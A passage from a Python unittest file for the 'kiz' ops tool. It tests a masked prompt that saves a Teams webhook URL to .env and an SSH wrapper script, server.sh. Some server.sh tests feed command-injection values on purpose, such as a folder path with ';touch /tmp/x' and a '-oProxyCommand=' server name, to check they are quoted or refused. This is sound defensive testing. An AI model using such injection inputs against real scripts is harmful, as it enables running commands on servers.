        self.assertIn(".env is a link; make it a plain file", shown)
        self.assertTrue(self.dotenv.is_symlink())
        self.assertEqual(real.read_text(), before)
        self.assert_told_not_saved(shown, ".env is a link; make it a plain file")

    def test_a_short_url_shows_a_star_for_each_character(self):
        url = "https://example.invalid/a"
        rc, shown, _ = self.type_in(url)
        self.assertEqual(rc, 0, shown)
        self.assertIn("TEAMS_SEC_URL: " + "*" * len(url) + "\r\n", shown)
        self.assertIn(f"Received: https://example.invalid/… ({len(url)} characters)", shown)

    def test_backspace_takes_back_the_last_character_and_its_star(self):
        rc, shown, _ = self.type_in(["h", "x", "\x7f"] + list("ttps://example.invalid/a") + ["b", "\b", "c"])
        self.assertEqual(rc, 0, shown)
        self.assertEqual(self.teams_lines(), ["TEAMS_SEC_URL=https://example.invalid/ac"])
        self.assertEqual(shown.count("\b \b"), 2)
        self.assertIn("(26 characters)", shown)

    def test_backspace_on_nothing_takes_nothing(self):
        rc, shown, _ = self.type_in(["\x7f"] + list("https://example.invalid/a"))
        self.assertEqual(rc, 0, shown)
        self.assertEqual(self.teams_lines(), ["TEAMS_SEC_URL=https://example.invalid/a"])
        self.assertNotIn("\b \b", shown)

    def test_backspace_past_forty_characters_takes_a_star_only_when_fewer_than_forty_are_left(self):
        url = "https://example.invalid/" + "a" * 18   # 42 characters
        rc, shown, _ = self.type_in(list(url) + ["\x7f", "\x7f", "\x7f"])
        self.assertEqual(rc, 0, shown)
        self.assertEqual(self.teams_lines(), [f"TEAMS_SEC_URL={url[:-3]}"])
        self.assertEqual(shown.count("\b \b"), 1)   # 42 → 41 → 40: still 40 stars; 40 → 39: one goes
        self.assertNotIn("*" * 40 + "…", shown)   # 39 characters in the end

    def test_when_kiz_server_runs_the_url_is_applied_and_a_test_is_sent(self):
        rc, shown, _ = self.type_in(self.URL, running=True)
        self.assertEqual(rc, 0, shown)
        # kiz.toml is checked with the new URL before kiz-core is made again, and kiz-core runs after it
        self.assertEqual(self.called(), ["kiz run --rm --no-deps kiz-core check-config", "kiz up -d kiz-core", "kiz core check-config",
                                         "kiz core bootstrap", "kiz core test-notify"])
        self.assertIn("Applied to Zabbix", shown)

    def test_a_step_that_fails_stops_there_and_says_what_still_uses_the_old_url(self):
        said = {"run --rm --no-deps kiz-core check-config":
                    ("config/kiz.toml does not read with the new URL (see above), so kiz-core still sends to the old one",
                     "./kiz update"),
                "up -d kiz-core": ("kiz-core did not start again with the new URL", "./kiz status"),
                "core check-config": ("kiz-core is not running with the new URL", "./kiz status"),
                "core bootstrap": ("Zabbix did not take the new URL, so its alerts still go to the old one, and no test "
                                   "was sent", "./kiz update")}
        for step, (words, cmd) in said.items():
            with self.subTest(step):
                self.calls.unlink(missing_ok=True)
                self.dotenv.write_text("TEAMS_SEC_URL=https://example.invalid/old\n")
                rc, shown, echo_back = self.type_in(self.URL, running=True, fail=step)
                self.assertEqual(rc, 1, shown)
                self.assertIn(f"kiz: {step} failed here", shown)   # kiz server's own reason first
                self.assertIn(words, self.said(shown))
                self.assertIn(cmd, shown)
                self.assertEqual(self.called()[-1], f"kiz {step}")   # nothing after the failed step
                self.assertNotIn("kiz core test-notify", self.called())
                self.assertNotIn("Applied to Zabbix", shown)
                self.assertEqual(self.teams_lines(), [f"TEAMS_SEC_URL={self.URL}"])   # .env keeps the new URL
                self.assertTrue(echo_back)

    def test_kiz_server_is_updated_with_the_terminal_back_to_normal(self):
        # the update can take minutes and print its own lines: what the user types meanwhile shows again
        (self.root / "kiz").write_text(f'#!/usr/bin/env bash\necho "kiz $* $(stty -a | grep -o -- "-\\?echo ")" '
                                       f'>> {self.calls}\n')
        rc, shown, _ = self.type_in(self.URL, running=True)
        self.assertEqual(rc, 0, shown)
        self.assertEqual(self.called(), ["kiz run --rm --no-deps kiz-core check-config echo", "kiz up -d kiz-core echo",
                                         "kiz core check-config echo", "kiz core bootstrap echo",
                                         "kiz core test-notify echo"])

    def test_nothing_typed_leaves_env_as_it_was(self):
        before = self.dotenv.read_text()
        rc, shown, _ = self.type_in("")
        self.assertEqual(rc, 1, shown)
        self.assertIn("nothing entered; .env unchanged", shown)
        self.assertEqual(self.dotenv.read_text(), before)

    def test_a_url_that_is_not_https_is_refused_and_env_is_unchanged(self):
        before = self.dotenv.read_text()
        rc, shown, _ = self.type_in("http://example.invalid/x")
        self.assertEqual(rc, 1, shown)
        self.assertIn("TEAMS_SEC_URL must be an https:// URL; .env unchanged", shown)
        self.assertIn("Received: 24 characters", shown)   # not https: no host is shown
        self.assertEqual(self.dotenv.read_text(), before)
        self.assertEqual(self.called(), [])

    def test_a_value_of_a_name_not_ending_in_url_need_not_be_https(self):
        rc, shown, _ = self.type_in("tok123", var="KIZ_TOKEN")
        self.assertEqual(rc, 0, shown)
        self.assertIn("KIZ_TOKEN=tok123", self.dotenv.read_text().splitlines())
        self.assertIn("Received: 6 characters", shown)

    def test_without_env_it_says_to_install_first(self):
        self.dotenv.unlink()
        rc, shown, _ = self.type_in(self.URL)
        self.assertEqual(rc, 1, shown)
        self.assertIn(".env not found: kiz is not installed here yet", shown)
        self.assertIn("./kiz install", shown)
        self.assertFalse(self.dotenv.exists())

    def test_ctrl_c_puts_the_terminal_back_and_leaves_env_as_it_was(self):
        before = self.dotenv.read_text()
        rc, shown, echo_back = self.type_in("https://x", end="ctrl-c")
        self.assertEqual(rc, 130, shown)
        self.assertTrue(echo_back, "the terminal was left changed after Ctrl-C")
        self.assertEqual(self.dotenv.read_text(), before)

    def test_stopped_by_term_it_ends_as_bash_does_and_puts_the_terminal_back(self):
        before = self.dotenv.read_text()
        rc, shown, echo_back = self.type_in("https://x", end="term")
        self.assertEqual(rc, 143, shown)   # 128 + TERM (15), as a shell stopped by TERM ends
        self.assertTrue(echo_back, "the terminal was left changed after TERM")
        self.assertEqual(self.dotenv.read_text(), before)

    def test_a_failed_save_leaves_env_and_no_copy_of_the_secrets(self):
        (self.bin / "mv").write_text("#!/usr/bin/env bash\necho 'mv: no room here' >&2\nexit 1\n")
        (self.bin / "mv").chmod(0o755)
        for running in (False, True):
            with self.subTest(running=running):
                before = self.dotenv.read_text()
                rc, shown, echo_back = self.type_in(self.URL, running=running)
                self.assertEqual(rc, 1, shown)
                self.assertEqual(self.dotenv.read_text(), before)
                self.assertEqual(list(self.root.glob(".env.*")), [])
                self.assertTrue(echo_back)
                self.assert_told_not_saved(shown, "mv: no room here")

    @unittest.skipIf(os.geteuid() == 0, "root writes in a read-only folder")
    def test_a_folder_kiz_cannot_write_in_leaves_env_and_says_so(self):
        before = self.dotenv.read_text()
        self.root.chmod(0o555)   # the new .env is written next to it first
        self.addCleanup(self.root.chmod, 0o755)
        rc, shown, echo_back = self.type_in(self.URL)
        self.assertEqual(rc, 1, shown)
        self.assertEqual(self.dotenv.read_text(), before)
        self.assertTrue(echo_back)
        self.assert_told_not_saved(shown, "mktemp: ")

    def assert_told_not_saved(self, shown, reason):
        """The reason from the tool that failed, then kiz's: what was not saved and where to look."""
        said = self.said(shown)
        told = ("ERROR: TEAMS_SEC_URL was not saved: .env keeps the old value (the reason is above). Who may write "
                ".env and its folder:")
        self.assertIn(told, said)
        self.assertLess(said.index(reason), said.index(told))
        # the command to copy, as the user's shell reads it
        shown_cmd = self.plain(shown).split("its folder:")[1].split()
        self.assertEqual(shlex.split(" ".join(shown_cmd)), ["ls", "-ld", str(self.root), str(self.root / ".env")])
        self.assertNotIn("Updated TEAMS_SEC_URL in .env", shown)
        self.assertNotIn("is not running here", shown)
        self.assertEqual(self.called(), [])

    def test_it_asks_only_on_a_terminal(self):
        before = self.dotenv.read_text()
        r = subprocess.run([str(self.root / "scripts" / "notify-set-teams-url.sh"), "TEAMS_SEC_URL"],
                           input=self.URL + "\n", capture_output=True, text=True, timeout=30)
        self.assertEqual(r.returncode, 1)
        self.assertIn("run this in an interactive terminal", r.stderr)
        self.assertEqual(self.dotenv.read_text(), before)

    def test_a_bad_or_missing_variable_name_is_refused_before_asking(self):
        script = str(self.root / "scripts" / "notify-set-teams-url.sh")
        for args, said in ((["teams_url"], "invalid variable name: teams_url"), (["A-B"], "invalid variable name: A-B"),
                           ([], "usage: scripts/notify-set-teams-url.sh VAR_NAME")):
            with self.subTest(args=args):
                r = subprocess.run([script, *args], capture_output=True, text=True, stdin=subprocess.DEVNULL,
                                   timeout=30)
                self.assertEqual(r.returncode, 1)
                self.assertIn(said, r.stderr)
                self.assertNotIn("interactive terminal", r.stderr)


class ServerScriptTest(unittest.TestCase):
    """scripts/server.sh: the production server over SSH (target in KIZ_SERVER or .kiz-server)."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        (self.root / "scripts").mkdir()
        shutil.copy(REPO / "scripts" / "server.sh", self.root / "scripts" / "server.sh")
        copy_ui_lib(self.root)
        (self.root / "bin").mkdir()
        ssh = self.root / "bin" / "ssh"
        ssh.write_text('#!/usr/bin/env bash\necho "ssh $*"\n')
        ssh.chmod(0o755)
        self.env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}"}
        self.env.pop("KIZ_SERVER", None)
        self.env.pop("KIZ_SERVER_DIR", None)

    def tearDown(self):
        self.tmp.cleanup()

    def run_server(self, *args, **env):
        return subprocess.run([str(self.root / "scripts" / "server.sh"), *args], capture_output=True, text=True,
                              env={**self.env, **env}, timeout=30)

    def test_no_target_says_how_to_set_it(self):
        r = self.run_server("status")
        self.assertEqual(r.returncode, 1)
        self.assertIn(".kiz-server", r.stderr)

    def test_status_and_logs_run_kiz_on_the_server(self):
        (self.root / ".kiz-server").write_text("monitor01\n")
        self.assertEqual(self.run_server("status").stdout.strip(), "ssh -o ClearAllForwardings=yes monitor01 cd kiz && ./kiz status")
        r = self.run_server("logs", "kiz-core", KIZ_SERVER="ops@10.0.0.5", KIZ_SERVER_DIR="/opt/kiz")
        self.assertEqual(r.stdout.strip(), "ssh -o ClearAllForwardings=yes -t ops@10.0.0.5 cd /opt/kiz && ./kiz logs -f --tail 100 kiz-core")

    def test_the_folder_on_the_server_is_one_quoted_word(self):
        # it goes into a command the server's shell runs: a space or ";" must not split it
        r = self.run_server("status", KIZ_SERVER="monitor01", KIZ_SERVER_DIR="/opt/my kiz;touch /tmp/x")
        self.assertEqual(r.stdout.strip(), "ssh -o ClearAllForwardings=yes monitor01 cd '/opt/my kiz;touch /tmp/x' && ./kiz status")
        r = self.run_server("logs", "it's\tx", KIZ_SERVER="monitor01")
        self.assertIn("./kiz logs -f --tail 100 'it'\\''s\tx'\n", r.stdout)

    def test_a_folder_under_the_home_folder_still_works(self):
        # KIZ_SERVER_DIR=~/kiz worked before the quoting: ~ must still mean the home folder there
        r = self.run_server("status", KIZ_SERVER="monitor01", KIZ_SERVER_DIR="~/my kiz")
        self.assertEqual(r.stdout.strip(), "ssh -o ClearAllForwardings=yes monitor01 cd ~/'my kiz' && ./kiz status")

    def test_status_keeps_its_colors_over_ssh(self):
        # over ssh the server's output is not a terminal: ask for colors when this terminal shows them
        r = self.run_server("status", KIZ_SERVER="monitor01", CLICOLOR_FORCE="1")
        self.assertEqual(r.stdout.strip(), "ssh -o ClearAllForwardings=yes monitor01 cd kiz && CLICOLOR_FORCE=1 ./kiz status")
        r = self.run_server("status", KIZ_SERVER="monitor01", CLICOLOR_FORCE="1", NO_COLOR="1")
        self.assertEqual(r.stdout.strip(), "ssh -o ClearAllForwardings=yes monitor01 cd kiz && ./kiz status")

    def test_a_server_name_that_looks_like_an_ssh_option_is_refused(self):
        r = self.run_server("status", KIZ_SERVER="-oProxyCommand=touch /tmp/x")
        self.assertNotEqual(r.returncode, 0)
        self.assertNotIn("ssh", r.stdout)

    def test_unknown_command_shows_usage(self):
        r = self.run_server("nope", KIZ_SERVER="monitor01")
        self.assertEqual(r.returncode, 2)
        self.assertIn("usage: ./kiz server", r.stderr)


if __name__ == "__main__":
    unittest.main()

